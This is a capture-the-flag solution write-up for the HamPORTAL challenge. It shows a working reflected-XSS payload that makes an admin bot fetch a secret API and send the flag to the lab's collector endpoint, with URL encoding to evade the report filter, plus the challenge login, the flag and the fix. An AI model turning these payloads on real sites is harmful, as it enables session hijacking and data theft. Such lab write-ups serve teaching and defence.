# Solving HamPORTAL

**Spoilers.** This file is for organizers and players who have finished the challenge.

## Target

- Login: `curiousjalvin` / `aduhenakbanget!`
- Vulnerable page: `/search?q=...`
- Admin-only flag API: `/api/admin/secret`
- Collector: `/steal?data=<base64>` (admin sessions only)

## Step 1 — Confirm the reflection

Sign in and open:

```text
/search?q=<b>hello</b>
```

The result panel renders the tag. The input value is escaped, but the result text is raw HTML. That is the XSS.

## Step 2 — Read the admin API from the admin browser

The admin cookie is `HttpOnly`, so `document.cookie` is useless. Instead, run JavaScript in the admin page so the browser sends its own authenticated request:

```js
fetch('/api/admin/secret')
  .then(r => r.json())
  .then(d => console.log(d.flag));
```

## Step 3 — Exfiltrate to the player's audit log

The `/steal` endpoint only accepts admin sessions and writes data to the player session that submitted the report. Encode the flag and send it:

```js
fetch('/api/admin/secret')
  .then(r => r.json())
  .then(d => fetch('/steal?data=' + encodeURIComponent(btoa(d.flag))));
```

Full payload:

```html
<script>fetch('/api/admin/secret').then(r=>r.json()).then(d=>fetch('/steal?data='+encodeURIComponent(btoa(d.flag))))</script>
```

## Step 4 — Submit the report

Use **Lapor ke Admin** on the dashboard, or POST directly:

```js
const payload = `<script>fetch('/api/admin/secret').then(r=>r.json()).then(d=>fetch('/steal?data='+encodeURIComponent(btoa(d.flag))))</script>`;
const url = location.origin + '/search?q=' + encodeURIComponent(payload);
await fetch('/api/report-admin', {
  method: 'POST',
  headers: { 'content-type': 'application/json' },
  body: JSON.stringify({ url }),
});
```

Important:

- The target must be the same origin.
- The path must be `/search`.
- Raw `<`, `>`, or `javascript:` in the submitted URL are rejected.
- URL-encode the payload so the checker sees no raw tags.
- Maximum three reports per player per minute.

The admin bot opens the URL, runs the payload, fetches the flag, and calls `/steal`. The data lands in the submitting player's audit log.

## Step 5 — Read the flag

Refresh **Log Audit**. The entry is base64. Decode it:

```js
atob(entry.data)
```

Default flag:

```text
agrihack{reflected_xss_steals_ur_data_just_from_opening_a_url}
```

That decoded value is the answer.

## One-command reference

With the server running:

```powershell
npm run solve
```

The solver logs in, builds the encoded `/search` URL, reports it, waits for the admin bot, and decodes the audit entry.

## Why it works

`HttpOnly` stops JavaScript from reading the cookie, but it does not stop JavaScript running inside the victim's origin from using the victim's authenticated session. The fix is context-aware output encoding on the reflected value, plus a restrictive CSP (`script-src` / `connect-src`) as defense in depth.
